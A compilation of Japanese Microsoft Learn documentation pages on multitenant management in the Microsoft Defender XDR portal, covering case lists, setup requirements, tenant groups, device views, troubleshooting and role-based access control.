### マルチテナント ポータルでケースを表示する

マルチテナントポータルでのケース体験は、[シングルテナントのMicrosoft Defenderポータル](https://learn.microsoft.com/ja-jp/defender-xdr/siem-defender-case-management)と似ていますが、いくつかの追加機能があります。

- **ケース**リストには**テナント**と**テナントID**の列があり、各ケースがどのテナントに属しているかを確認できます。
- 多くのテナントを管理している場合は、ケースリストをテナントごとに検索、ソート、または絞り込みが可能です。 既存のソート、フィルター、検索機能も複数のテナント間で一つの統合ビューで動作します。
- ロールベースのアクセス制御 (RBAC) 設定はテナント レベルで適用されるため、アクセス権を持つテナントのケースのみが表示されます。

[Image: Microsoft Defenderマルチテナントポータルのケースリストのスクリーンショットです。]

詳細については、[Microsoft Defenderポータルのケース管理](https://learn.microsoft.com/ja-jp/defender-xdr/siem-defender-case-management)をご覧ください。

### マルチテナントポータルでケースを管理する

マルチテナントケースリストから複数のテナントのケースを管理します。

ケースを管理する方法:

1. [Microsoft Defenderのマルチテナントポータル](https://mto.security.microsoft.com)にアクセスしてください。
2. **[Cases]** (ケース) を選択します。
3. レビューしたい案件を選択してください。
4. プレビューペインでケースの詳細を確認しましょう。
5. ケース詳細ページを開くには、ケース名を選択してください。

ケース詳細ページを開くと、テナント専用のMicrosoft Defenderポータルでケースが開きます。 その入居者の状況に応じて調査や対応を続けることができます。

利用可能な行動は、ケースの種類、あなたの許可、そしてケースが所在する借主によって異なります。

詳細については、[Microsoft Defenderポータルのケース管理](https://learn.microsoft.com/ja-jp/defender-xdr/siem-defender-case-management)をご覧ください。

### 入居者間のインシデントケースを管理

マルチテナントケースリストを使って、テナント間でインシデントケースをトリアージし優先順位付けしましょう。 インシデントケースは、アナリストが関連するアラート、影響を受けた資産、証拠、活動、タスクを調査し対応するのに役立ちます。

入居者間のインシデントケースを管理するために:

1. [Microsoft Defenderのマルチテナントポータル](https://mto.security.microsoft.com)にアクセスしてください。
2. **[Cases]** (ケース) を選択します。
3. ケースリストを絞り込み、対応が必要な事案を検索してください。
4. インシデントケースを選択して詳細を確認してください。
5. インシデントケースを開いて、より深い調査や対応を依頼してください。

詳細については、以下を参照してください:

- [Microsoft Defenderポータルでインシデント案件を優先順位付け](https://learn.microsoft.com/ja-jp/defender-xdr/prioritize-incident-cases)
- [Microsoft Defenderポータルでインシデントケースを管理](https://learn.microsoft.com/ja-jp/defender-xdr/manage-incident-cases)
- [Microsoft Defenderポータルでインシデントケースを調査](https://learn.microsoft.com/ja-jp/defender-xdr/investigate-incident-cases)

### マルチテナントポータルで汎用ケースを作成します

マルチテナントポータルから汎用ケースを作成できます。

一般的なケースを作成するには:

1. マルチテナント ポータルの [ **ケース** ] ページで、[ **+ 作成**] を選択します。
2. ケース **作成** ペインで、ケースを作成したいテナントを選択します。
3. ケースの詳細を入力してからケースを保存します。

[Image: Microsoft Defenderマルチテナントポータルでケースを作成するスクリーンショット。]

テナントごとに許可される最大数は 100,000 ケースです。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/mto-overview"} -->
## マルチテナント管理のMicrosoft Defender - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/mto-overview
- Summary: Microsoft Defender ポータルでの Microsoft Defender XDR と Microsoft Sentinel のマルチテナント管理について説明します。

Defender ポータルでの Microsoft Defender XDR と Microsoft Sentinel のマルチテナント管理では、管理するすべてのテナントを 1 つの統合ビューでセキュリティ運用チームに提供します。 このビューを使用すると、チームはインシデントをすばやく調査し、複数のテナントからのデータ間で高度なハンティングを実行できるため、セキュリティ操作が向上します。

### Microsoft Sentinel のサポート

テナントごとに、Defender ポータルを使用すると、Microsoft Sentinel 用の 1 つのプライマリ ワークスペースと複数のセカンダリ ワークスペースに接続できます。 この記事のコンテキストでは、ワークスペースは、Microsoft Sentinel が有効になっている Log Analytics ワークスペースです。

Microsoft Sentinel ワークスペースを持つテナントが Defender ポータルにオンボードされている場合は、次のことができます。

- セキュリティ情報とイベント管理 (SIEM) データと eXtended Detection and Response (XDR) データ全体のインシデントとアラートをトリアージします。
- 複数のテナント間で SIEM データと XDR データを事前に検索します。
- 複数のテナント間でケースを管理します。

各ワークスペースは、シングルテナント シナリオと同様に、テナントごとに Defender ポータルに個別にオンボードする必要があります。

詳細については、以下を参照してください:

- [Microsoft Sentinel を Microsoft Defender XDR に接続する](https://learn.microsoft.com/ja-jp/azure/sentinel/microsoft-sentinel-onboard)
- [マルチテナント組織のドキュメント](https://learn.microsoft.com/ja-jp/azure/active-directory/multi-tenant-organizations/)
- [Defender ポータル内の複数の Microsoft Sentinel ワークスペース](https://learn.microsoft.com/ja-jp/azure/sentinel/workspaces-defender-portal)

### 機能の可用性

マルチテナント管理は、米国政府のお客様にも利用できます。 GCC、GCC High、DoD、および Commercial のお客様の特定のシナリオについては、次の表を参照してください。

| シナリオ | 可用性 |
| --- | --- |
| マルチテナント管理 | GCC、GCC High、DoD、および商用のすべての顧客が利用できます。 |
| クラウド間コラボレーション | - DoD と GCC High の両方のお客様は、お互いのクラウド内のテナントを管理できます。  - GCC のお客様は、商用クラウドでテナントを管理できます。 |

### マルチテナント管理の利点

Defender XDR と Defender ポータルの Microsoft Sentinel のマルチテナント管理で得られる主な利点には、次のようなものがあります。

- **テナント間でインシデントとケースを一元管理する場所**: 統合ビューを使用すると、SOC アナリストは、複数のテナント間でインシデントとケースを調査するために必要なすべての情報を提供し、サインインとサインアウトを行う必要がなくなります。
- **合理化された脅威ハンティング**: マルチテナント サポートにより、SOC チームはMicrosoft Defender XDR高度なハンティング機能を使用して、複数のテナント間で脅威を事前に検出するKusto 照会言語 (KQL) クエリを作成できます。
- **パートナー向けの複数顧客管理**: マネージド セキュリティ サービス プロバイダー (MSSP) パートナーは、1 つのウィンドウを通じて、複数の顧客のケース、セキュリティ インシデント、アラート、脅威ハンティングを可視化できるようになりました。

### マルチテナント管理には何が含まれますか?

Defender ポータルの Microsoft Defender XDR と Microsoft Sentinel のマルチテナント管理でアクセスできるテナントごとに、次の主要な機能を使用できます。

| 能力 | 説明 |
| --- | --- |
| **インシデント & アラート**&gt;**[事件](https://learn.microsoft.com/ja-jp/defender-xdr/mto-incidents-alerts)** | 複数のテナントから発生したインシデントを管理します。 |
| **インシデント & アラート**&gt;**[アラート](https://learn.microsoft.com/ja-jp/defender-xdr/mto-incidents-alerts)** | 複数のテナントから発生したアラートを管理します。 |
| **[ケース](https://learn.microsoft.com/ja-jp/defender-xdr/mto-manage-cases)** | 複数のテナントから発生したケースを管理します。 |
| **ハンティング**&gt;**[高度なハンティング](https://learn.microsoft.com/ja-jp/defender-xdr/mto-advanced-hunting)** | 複数のテナント間での侵入試行と侵害アクティビティを同時に事前に検出します。 |
| **ハンティング**&gt;**[カスタム検出ルール](https://learn.microsoft.com/ja-jp/defender-xdr/custom-detections-overview)** | 複数のテナント間でカスタム検出ルールを表示および管理します。 |
| **アセット**&gt;**デバイス**&gt;**[テナント](https://learn.microsoft.com/ja-jp/defender-xdr/mto-tenant-devices)** | すべてのテナントとテナント固有のレベルで、デバイスの種類、デバイスの値、オンボード状態、リスクの状態など、さまざまな値のデバイス数を調べることができます。 |
| **エンドポイント**&gt;**脆弱性管理**&gt;**[ダッシュ ボード](https://learn.microsoft.com/ja-jp/defender-xdr/mto-dashboard)** | Microsoft Defender 脆弱性の管理 ダッシュボードでは、セキュリティ管理者とセキュリティ運用チームの両方に、複数のテナントにわたる集約された脆弱性管理情報が提供されます。 |
| **エンドポイント**&gt;**脆弱性管理**&gt;**[テナント](https://learn.microsoft.com/ja-jp/defender-xdr/mto-dashboard)** | すべてのテナントとテナント固有のレベルで、公開されているデバイス、セキュリティに関する推奨事項、弱点、重要な CVEs など、さまざまな値にわたる脆弱性管理情報を調べる。 |
| **構成**&gt;**設定** | アクセスできるテナントを一覧表示します。 このページを使用して、テナントを表示および管理します。 |
| **マルチテナント管理**&gt;**[テナント グループ](https://learn.microsoft.com/ja-jp/defender-xdr/mto-tenant-groups)** | 管理するテナントを名前付きグループに整理し、それらのグループ間でマルチテナント ビューを切り替えます。 |

### 制限事項

Mutitenant 管理では、マルチテナントの単一ワークスペースがサポートされます。 つまり、Lighthouse を使用せずに Advanced Hunting を使用して、複数のテナントとそのプライマリ ワークスペースに対してクエリを実行できます。 別のテナントにあるセカンダリ ワークスペースに対してクエリを実行する場合 (高度なハンティング、分析ルール、ワークブックなどから)、[Azure Lighthouse](https://learn.microsoft.com/ja-jp/azure/lighthouse/) が必要です。 これらのクエリでは、マルチテナント管理ポータルまたは `security.microsoft.com`から workspace() 演算子を使用します。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/mto-requirements"} -->
## Microsoft Defender のマルチテナント管理の設定 - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/mto-requirements
- Summary: Defender ポータルでMicrosoft Defender XDRとMicrosoft Sentinelのマルチテナント管理を開始するために必要な手順について説明します。

この記事では、Defender ポータルでMicrosoft Defender XDRとMicrosoft Sentinelのマルチテナント管理の使用を開始するために必要な手順について説明します。

1. 要件を確認する
2. テナントアクセスを確認する
3. Microsoft Defender のマルチテナント管理をセットアップする

注:

- マルチテナント管理では、マルチテナント ユーザーとマネージド テナント間の相互作用に、データへのアクセスと構成の管理が含まれる可能性があります。 これらのアクションを実行する機能は、マネージド テナントがマルチテナント ユーザーに付与したアクセス許可によって決まります。
- [データ プライバシー](https://learn.microsoft.com/ja-jp/defender-xdr/data-privacy)、[ロールベースのアクセス制御 (RBAC)](https://learn.microsoft.com/ja-jp/defender-xdr/m365d-permissions)、[ライセンス](https://learn.microsoft.com/ja-jp/defender-xdr/prerequisites#licensing-requirements)は、マルチテナント管理Microsoft Defender尊重されます。

### システム要件を確認する

次の表に、Defender ポータルでMicrosoft Defender XDRとMicrosoft Sentinelにマルチテナント管理を使用するために必要な基本的な要件を示します。

| 要件 | 説明 |
| --- | --- |
| Microsoft Defender XDRの前提条件 | [Microsoft Defender XDRの前提条件](https://learn.microsoft.com/ja-jp/defender-xdr/prerequisites)を満たしていることを確認する |
| 米国政府機関のお客様向けの Microsoft Defender XDR | 次の該当する[ライセンス要件](https://learn.microsoft.com/ja-jp/defender-xdr/usgov#licensing-requirements)があるかどうかを確認します |
| マルチテナントアクセス | マルチテナント管理でアクセス権を持つデータを表示および管理するには、必要なアクセス権があることを確認する必要があります。 **Microsoft Defenderデータの**場合は、次のいずれかが必要です。  - [きめ細かい委任された管理者特権 (GDAP)](https://learn.microsoft.com/ja-jp/partner-center/gdap-introduction) - [Microsoft Entra B2B 認証](https://learn.microsoft.com/ja-jp/azure/active-directory/external-identities/what-is-b2b)**Microsoft Sentinel データに対してテナント間クエリを実行するには**、[lighthouse Azure](https://learn.microsoft.com/ja-jp/azure/lighthouse/overview)設定する必要があります。 たとえば、高度なハンティングルールと分析ルールで `workspace()` 演算子を使用してクロスワークスペース クエリを実行する場合です。 |
| アクセス許可 | マルチテナント管理で関連するデータを表示および管理するには、ユーザーに個々のテナント レベルで正しいロールとアクセス許可を割り当てる必要があります。 詳細については、次を参照してください。 - [Microsoft Entra のグローバル ロールを使用して Microsoft Defender XDR へのアクセスを管理する](https://learn.microsoft.com/ja-jp/defender-xdr/m365d-permissions) - [Microsoft Defender XDRのロールベースのアクセス制御のカスタム ロール](https://learn.microsoft.com/ja-jp/defender-xdr/custom-roles) 大規模な複数のユーザーにアクセス許可を付与する方法については、「 [エンタイトルメント管理とは](https://learn.microsoft.com/ja-jp/azure/active-directory/governance/entitlement-management-overview)」を参照してください。 |
| セキュリティ情報とイベント管理 (SIEM) データ (省略可能) | 拡張検出と応答 (XDR) データに SIEM データを含めるには、1 つ以上のテナントに、Microsoft DefenderにオンボードされたMicrosoft Sentinel ワークスペースを含める必要があります。 詳細については、「[Microsoft SentinelをMicrosoft Defender XDRに接続する](https://learn.microsoft.com/ja-jp/azure/sentinel/microsoft-sentinel-onboard)」を参照してください。Defender ポータルを使用すると、1 つのプライマリ ワークスペースと、Microsoft Sentinel用の複数のセカンダリ ワークスペースに接続できます。 詳細については、「[Defender ポータルの複数のMicrosoft Sentinel ワークスペース」を](https://go.microsoft.com/fwlink/p/?linkid=2310579)参照してください。 Microsoft Sentinel データへのアクセスは、[Microsoft Entra B2B 認証](https://learn.microsoft.com/ja-jp/azure/active-directory/external-identities/what-is-b2b)を通じて利用できます。 Microsoft Sentinelでは、[現時点では詳細な委任された管理者特権 (GDAP)](https://learn.microsoft.com/ja-jp/partner-center/gdap-introduction) はサポートされていません。 |

マルチテナント管理でデータが不足しないように、テナントごとに[多要素認証信頼](https://learn.microsoft.com/ja-jp/azure/active-directory/external-identities/authentication-conditional-access)Microsoft Defender設定することをお勧めします。

### テナントアクセスを確認する

Microsoft Defender のマルチテナント管理でアクセスできるデータを閲覧および管理するには、必要なアクセス許可が付与されていることを確認する必要があります。 表示および管理するテナントごとに、次のいずれかが必要です。

- Microsoft Entra B2B を使用してテナント アクセスを確認する
- GDAP を使用してテナント アクセスを確認する

#### Microsoft Entra B2B を使用してテナント アクセスを確認する

Microsoft Entra B2Bでテナントアクセスを確認するには以下の手順を実行してください:

1. [ [マイ アカウント](https://myaccount.microsoft.com/organizations)] に移動します。
2. **組織 &gt; コラボレーションしている他の組織** で、ゲストとしてアクセスできる組織の一覧を確認できます。

    [Image: myaccount ポータルの組織のスクリーンショット]
3. 管理する予定のすべてのテナントが一覧に表示されていることを確認します。
4. テナントごとに、[Microsoft Defender ポータル](https://security.microsoft.com/?tid=tenant_id)に移動し、サインインして、テナントに正常にアクセスできることを検証します。

#### GDAP を使用してテナント アクセスを確認する

GDAP は、Microsoft Sentinel データではサポートされておらず、Defender データへのアクセスのみを提供します。

1. [Microsoft パートナー センター](https://partner.microsoft.com/commerce/granularadminaccess/list)に移動します。
2. [ **顧客** ] で、ゲスト アクセス権を持つ組織の一覧を確認できます。
3. 管理する予定のすべてのテナントが一覧に表示されていることを確認します。
4. テナントごとに、[Microsoft Defender ポータル](https://security.microsoft.com/?tid=tenant_id)に移動し、サインインして、テナントに正常にアクセスできることを検証します。

### マルチテナント管理を設定する

マルチテナント管理Microsoft Defender初めて使用するときは、表示および管理するテナントを設定する必要があります。 次の手順をお試しください。

1. [Microsoft Defender マルチテナント管理](https://mto.security.microsoft.com/)にサインイン
2. [ **テナントの追加] を選択します**。

    [Image: Microsoft Defender マルチテナント ポータルのセットアップ画面のスクリーンショット]
3. 管理するテナントを選択し、[**追加**] を選択します

注:

Microsoft Defenderマルチテナント ビューには、現在、100 個のターゲット テナントの制限があります。

マルチテナント管理で使用できる機能がナビゲーション バーに表示され、すべてのテナントのセキュリティ データを表示および管理する準備が整いました。

[Image: マルチテナント管理Microsoft Defenderスクリーンショット。]
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/mto-tenant-devices"} -->
## マルチテナント管理のデバイス - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/mto-tenant-devices
- Summary: Microsoft Defender XDRのマルチテナント管理におけるマルチテナント デバイス ビューについて説明します。

**適用対象:**

- [Microsoft Defender XDR](https://learn.microsoft.com/ja-jp/defender-xdr/microsoft-365-defender)

マルチテナント管理の [ **デバイス]** ページを使用すると、テナントとデバイスをすばやく管理できます。

### テナント デバイスの一覧

マルチテナント管理の [テナント] ページには、アクセスできる各テナントが一覧表示されます。 各テナント ページには、デバイスとデバイスの種類の数、価値の高い高露出デバイスの数、オンボードに使用できるデバイスの数などの詳細が含まれています。

[Image: [デバイス] ページの [Microsoft Defender XDR テナント] リストのスクリーンショット]

ページの上部には、テナントの数と、すべてのテナントでオンボードまたは検出されたデバイスの数を表示できます。 また、次のように識別されるデバイスの合計数を確認することもできます。

- 高リスク
- 高い露出
- インターネット向け
- オンボーディング可能。
- 新しく検出された
- 高値

テナント名を選択して、すべてのデータとインベントリ関連のアクションを使用できる[Microsoft Defender XDR](https://security.microsoft.com/machines) ポータルでそのテナントのデバイス インベントリに移動します。

### デバイス一覧

[デバイス インベントリ] ページには、アクセス権を持つ各テナント内のすべてのデバイスが一覧表示されます。 このページは、**テナント名**の列が追加された [Defender for Endpoint デバイス インベントリ](https://learn.microsoft.com/ja-jp/defender-endpoint/machines-view-overview)と似ています。 さらに、デバイス インベントリ ページには、ネットワーク、IOT、および未分類のデバイス タブがありません。

デバイス インベントリ ページに移動するには、Microsoft Defender XDRのナビゲーション メニューで **[資産] &gt; [デバイス**] を選択します。

[Image: マルチテナント管理用の [Microsoft Defender XDR デバイス] ページのスクリーンショット]

ページの上部には、すべてのテナントのデバイス、重要な資産、高リスク デバイス、インターネットに接続するデバイスの合計数が表示されます。

検索機能を使用して特定のデバイスを検索できます。 次のフィールドに従ってデバイス一覧を並べ替えてフィルター処理して、ビューをカスタマイズできます。

- テナント名
- リスク レベル
- 重要度レベル
- 軽減の状態
- クラウド プラットフォーム
- オペレーティング システム (OS) プラットフォーム
- Windows OS のバージョン
- センサーの正常性状態
- ウイルス対策の状態
- Tags
- 初回確認
- インターネット向け
- グループ
- 除外状態
- 管理されている

デバイスを管理するには、一覧から特定のデバイスを選択します。 タグの管理、デバイスの除外、レポートの不正確さなどのデバイス管理タスクは、デバイス一覧の上部で使用できるようになります。

[Image: デバイス インベントリリストからデバイスを選択するスクリーンショット]

デバイス名をクリックしてデバイスを選択すると、デバイス ページが新しいタブで開きます。さらに、新しいタブでデバイスに他のアクションを適用できます。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/mto-tenant-groups"} -->
## Microsoft Defender マルチテナント管理でテナント グループを作成および管理する - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/mto-tenant-groups
- Summary: Microsoft Defender ポータルでテナント グループを作成し、マルチテナント ビューをグループ間で切り替える方法について説明します。

Microsoft Defender マルチテナント管理のテナント グループを使用すると、管理するテナントを名前付きコレクションに整理し、それらの間でマルチテナント ビューを切り替えることができます。 テナント グループを使用して、アクセス権を持つすべてのテナントを一度に表示するのではなく、単一の顧客、事業単位、または地理的リージョンに属するテナントなど、特定のテナント セットに焦点を当てます。

Note

コンテンツ配布用の *テナント グループ* の以前の使用は、 [配布プロファイルを使用したコンテンツ配布](https://learn.microsoft.com/ja-jp/defender-xdr/mto-distribution-profiles)と呼ばれるようになりました。 *テナント グループ*という名前は、この記事で説明されているように、マルチテナント ビューを切り替えるために作成したテナントのグループを指すようになりました。

### 前提条件

テナント グループを作成する前に、テナントを Microsoft Defender マルチテナント ポータルにオンボードします。 グループを作成または編集すると、オンボードされたテナントのみが表示されます。

セットアップ手順については、「[Microsoft Defenderマルチテナント管理の設定](https://learn.microsoft.com/ja-jp/defender-xdr/mto-requirements)」をご覧ください。 テナント管理については、「[Microsoft Defenderのマルチテナント管理でテナント管理](https://learn.microsoft.com/ja-jp/defender-xdr/mto-tenants)」をご覧ください。

### 必要なアクセス許可

テナント グループにアクセスするには、次のアクセス許可が必要です。

**Microsoft Entra ID ロール**

- [セキュリティ管理者](https://learn.microsoft.com/ja-jp/entra/identity/role-based-access-control/permissions-reference#security-administrator)
- [セキュリティオペレーター](https://learn.microsoft.com/ja-jp/entra/identity/role-based-access-control/permissions-reference#security-operator)

**製品固有の RBAC (Microsoft Defender for Endpoint や Microsoft Defender for Identity など)**

- [セキュリティ管理者](https://learn.microsoft.com/ja-jp/entra/identity/role-based-access-control/permissions-reference#security-administrator)
- 複数の製品にまたがってアクセスできるカスタムRBACロール。 詳細については、 [ロールベースのアクセス制御については「カスタムロール」](https://learn.microsoft.com/ja-jp/defender-xdr/custom-roles)を参照してください。

**[統一されたロールベースのアクセス制御 (URBAC)](https://learn.microsoft.com/ja-jp/defender-xdr/manage-rbac)**

- テナント グループを表示するには、*Security / read* が必要です
- テナント グループを作成するための*セキュリティ/管理*

URBAC のアクセス許可の詳細については、 [マルチテナント管理のための統合ロールベースのアクセス制御 (URBAC) の管理に関するページを](https://learn.microsoft.com/ja-jp/defender-xdr/mto-urbac)参照してください。

ユーザーはB2Bや [細かい権限委譲管理者権限(GDAP)](https://learn.microsoft.com/ja-jp/partner-center/gdap-introduction)を通じてアクセスできるテナントのみを確認できます。 テナントグループには、ユーザーが見えないテナントも含めることができます。

### テナント グループにアクセスする

テナント グループにアクセスするには、次の手順に従います。

1. 適切な管理資格情報を使用して [Microsoft Defender ポータル](https://security.microsoft.com) にサインインします。
2. **[マルチテナント管理**&gt;**テナント グループ**] に移動します。

[ **テナント グループ** ] ページを初めて開くと、[ **個人用プライベート グループ**] が表示されます。このグループには、以前のマルチテナント設定のすべてのテナントが含まれています。 **個人用プライベート グループ**に対してテナントを追加または削除することはできますが、削除することはできません。

### テナント グループを作成する

テナント グループを作成するには、次の手順に従います。

1. [ **テナント グループ** ] ページで、[ **+ テナント グループの作成**] を選択します。
2. テナント グループのわかりやすい名前を入力します。
3. 必要に応じて、説明を入力します。
4. グループに追加するテナントを選択します。
5. **を選択して**を作成します。

### テナント グループ間でビューを切り替える

マルチテナント ビューを別のテナント グループに切り替えるには、次の手順に従います。

1. マルチテナント ポータルの左上隅で、[マルチテナント **管理を開く**] を選択します。
2. 表示するテナント グループを選択します。

    [Image: Microsoft Defender ポータルの [マルチテナント ビュー設定] ページのスクリーンショット。右上隅に [マルチテナント管理を開く] アイコンが強調表示されています。]

グループを変更した後は、ポータルがそのグループのテナントのデータのみを表示するか確認してください。

もし誰かがグループを開いている間に変更すると、ポータルに通知が表示されます。 新しいデータを読み込むためにリフレッシュしてください。

[Image: [更新と再読み込み] ボタンと [キャンセル] ボタンを含む [グループの変更が検出されました] ダイアログのスクリーンショット。]

### テナント グループを編集する

テナント グループを編集するには、次の手順に従います。

1. **[マルチテナント管理**&gt;**テナント グループ**] に移動します。
2. 変更するテナント グループを選択し、[編集] を選択 **します**。
3. 必要に応じてテナントを追加または削除し、変更を保存します。
4. 編集したテナント グループにビューを切り替えて、更新されたメンバーシップがデータに反映されていることを確認します。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/mto-tenants"} -->
## Microsoft Defender のマルチテナント管理でテナントを管理する - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/mto-tenants
- Summary: Microsoft Defender マルチテナント管理におけるテナント一覧について学ぶ

Microsoft Defender のマルチテナント管理の [設定] ページでテナントを追加または削除します。

### [テナント] ページを表示する

マルチテナント管理に表示されるテナントの一覧を表示するには、Microsoft Defender マルチテナント管理の [\[設定\] ページ](https://mto.security.microsoft.com/mtosettings) に移動します:

[Image: Microsoft Defender のマルチテナント管理のスクリーンショット]

**[設定]** ページでは、次のことができます。

- **テナントの追加**: [**テナントの追加]** を選択&gt; [テナントの追加] &gt;追加するテナントを選択**します**。
- 一覧からテナントを選択して、そのテナントの[Microsoft Defender ポータル](https://security.microsoft.com)を開きます。
- **テナントを削除する: 削除**するテナントを選択 &gt; [削除] を選択 **します**。

### マルチテナント管理状態インジケーター

マルチテナント管理状態インジケーターは、データ読み込みの問題やアクセス許可の問題など、表示しているページにデータの問題が存在するかどうかに関する情報を提供します。 ページの右下隅にインジケーターが表示されます。

問題がない場合、状態インジケーターは緑色のチェックマークです。

- [Image: データの問題なし]

問題が存在する場合、状態インジケーターに赤い警告記号が表示されます。

- [Image: データの問題]

赤い警告記号にカーソルを合わせると、発生した問題とテナント情報が表示されます。 各セクションを展開すると、この問題が発生したすべてのテナントが表示されます。

- [Image: テナント データの問題]
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/mto-troubleshoot"} -->
## マルチテナント管理のMicrosoft Defenderに関する問題のトラブルシューティング - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/mto-troubleshoot
- Summary: マルチテナント管理のMicrosoft Defenderの問題と、それらを修正またはトラブルシューティングする方法について説明します。

この記事では、Microsoft Defenderでマルチテナント管理を使用するときに発生する可能性のある問題について説明します。 これらの問題のトラブルシューティング方法に関するガイダンスを提供します。

### テナントの追加または削除に関する問題

テナントを追加または削除すると、次のようなエラーが発生する可能性があります。

[Image: テナントの追加中のエラー メッセージのスクリーンショット]

[Image: テナントの削除中のエラー メッセージのスクリーンショット]

この問題は、ページを更新してもう一度試すことで解決されます。

### 一部のテナントが一覧に表示されない

[設定] ページでテナントの一覧を読み込むと、次のエラー メッセージが表示されます。

[Image: 一部のテナントのみがページに正しく読み込まれるエラー メッセージのスクリーンショット]

この問題は、Azure Resource Manager アプリで多要素認証 (MFA) を必要とする[条件付きアクセス ポリシー](https://learn.microsoft.com/ja-jp/entra/identity/conditional-access/overview)が原因です。

この問題を解決するには、*Microsoft 365 Security and Compliance Center アプリ (80ccca67-54bd-44ab-8625-4b79c4dc7775)* を Azure Resource Manager アプリと同じ条件付きアクセス ポリシーに追加します。 この軽減策は、ユーザーがMicrosoft Defender ポータルにサインインしようとしたときに、配信元テナントに MFA を適用します。

Microsoft Entra 管理センターのポリシー設定の例を次に示します。

[Image: 条件付きアクセス ポリシー設定ページのスクリーンショット]

### クロスクラウド テナント管理でのコンテンツ割り当ての失敗

配布プロファイルにコンテンツを割り当てると、次のエラーが表示されます。

[Image: テナントにコンテンツを割り当てる際のアクセス許可エラーのスクリーンショット]

クロスクラウド テナントがディストリビューション プロファイルに追加され、その後、クラウド間の可視性から削除されると、テナントの名前がテナントの一覧から削除され、コンテンツ管理に使用できなくなるため、エラーが発生します。 これは、クラウド間テナント管理の制限事項として認識されており、現在検討中です。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/mto-urbac"} -->
## マルチテナント管理で統一されたロールベースのアクセス制御を管理する - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/mto-urbac
- Summary: Microsoft Defender ポータルで、複数のテナントにわたる統一されたロールベースのアクセス制御 (URBAC) のロールを表示、作成、編集、削除、およびインポートする方法について説明します。

Microsoft Defenderマルチテナント管理ポータルを使用して、複数のテナント間で統一されたロールベースのアクセス制御 (URBAC) を管理します。 すべてのテナントのアクセス許可とアクセスを 1 か所で表示できます。 これらのアクセス許可は、中央の場所から管理することもできます。 以下のセクションでは、カスタムロールの表示、ロールの作成または編集、ロールの削除、テナントワークロードからのインポート方法について説明します。

### カスタム ロールを表示する

マルチテナント ポータルで、&gt; を選択して **アクセス許可 & ロール ページ** に移動します。

[Image: メインの [アクセス許可とロール] ページのスクリーンショット]

**権限&ロールの**ページからカスタムロールを作成または編集できます。 ロールをインポートおよび削除することもできます。 **Search** 関数を使用して、特定のロールを検索します。 結果を絞り込むには、データ ソース、アクセス許可カテゴリ、担当者の種類、またはテナント名でロールをフィルター処理します。

### カスタムロールを作成または編集

カスタム ロールを作成して、特定のデータへのアクセスを柔軟に制御できます。 カスタム ロールを作成するには、次の手順に従います。

1. Microsoft Defenderでマルチテナント管理にサインインし、[**システム &gt;のアクセス許可]** に移動します。
2. [ **カスタム ロールの作成**] を選択します。

    [Image: ロールの作成オプションを強調表示しているスクリーンショット]
3. ドロップダウン メニューで、新しいロールを作成するテナントを選択します。 **続行**を選択します。

    [Image: テナントドロップダウン メニューのスクリーンショット]
4. [ **基本** ] ページで、ロールの名前と説明を入力します。 **次へ**を選択します。

    [Image: [基本] ページのスクリーンショット]
5. [ **アクセス許可]** ページで、ロールの適切なアクセス許可を選択します。
6. 選択したアクセス許可に基づいて新しいウィンドウが開きます。 ロールの適切なアクセス許可を選択し、[ **適用**] を選択します。 次に例を示します。

    [Image: [アクセス許可の割り当て] ウィンドウのスクリーンショット]
7. **[次へ**] を選択して、次のページに進みます。
8. [**割り当て] ページで、[割り当ての** **追加]** または [**割り当ての作成**] を選択して、ユーザーとデータ ソースを割り当てます。
9. [ **割り当ての追加** ] ウィンドウで、割り当ての名前を入力します。 割り当てるチーム メンバーを追加します。 アクセス可能なデータソースと必要なアイデンティティスコープを選択し、「 **追加**」を選択します。

    以下のスクリーンショットは「 **割り当てを追加」** ペインの例を示しています:

    [Image: [割り当ての追加] ウィンドウのオプションのスクリーンショット]
10. **次へ**を選択します。 **確認して完了** ページで、入力した内容を確認します。 このページでは、カスタム ロールの名前と説明、アクセス許可、割り当てを編集できます。
11. [ **送信] を** 選択して、カスタム ロールの作成を完了します。

既存のロールを編集するには、[アクセス許可とロール] の一覧でロール名の横にある 3 つのドットを選択し、[編集] を選択 **します**。

[Image: [アクセス許可] ページの [編集] オプションのスクリーンショット]

### ロールの削除

警告

ロールの削除は永続的であり、そのロールのすべてのアクセス割り当てが削除されます。 続行する前に、選択したロールを慎重に確認してください。

ロールを削除するには、一覧から 1 つ以上のロールを選択します。 異なるテナントからロールを選択し、その後 **「ロールを削除」**を選択できます。

[Image: 削除する複数のロールの選択が強調表示されているスクリーンショット]

単一のロールを削除するには、ロール名の横にある3つの点を選択し、「 **削除**」を選択します。

[Image: [アクセス許可] ページの [削除] オプションのスクリーンショット]

[ **ロールの削除]** オプションは、特定のロールを編集するときにも使用できます。

[Image: [ロールの編集] ウィンドウの [削除] オプションを強調表示しているスクリーンショット]

### 役割をインポート

テナントのワークロードから既存のロールをインポートして、アクセス許可と割り当てを移行できます。 インポートされたロールは、[アクセス許可とロール] の一覧で使用できるようになります。

ロールをインポートするには、次の手順に従います。

1. [ **システム &gt; のアクセス許可]** に移動します。
2. **ロールのインポート** を選択します。
3. [ **ロールのインポート** ] ウィンドウで、ドロップダウン メニューでロールをインポートするテナントを選択します。 **続行**を選択します。
4. [ワークロード] ページ **で** 、インポート元のワークロードを選択します。 **次へ**を選択します。

    [Image: ロールのインポート シナリオの [ワークロード] ページのスクリーンショット]
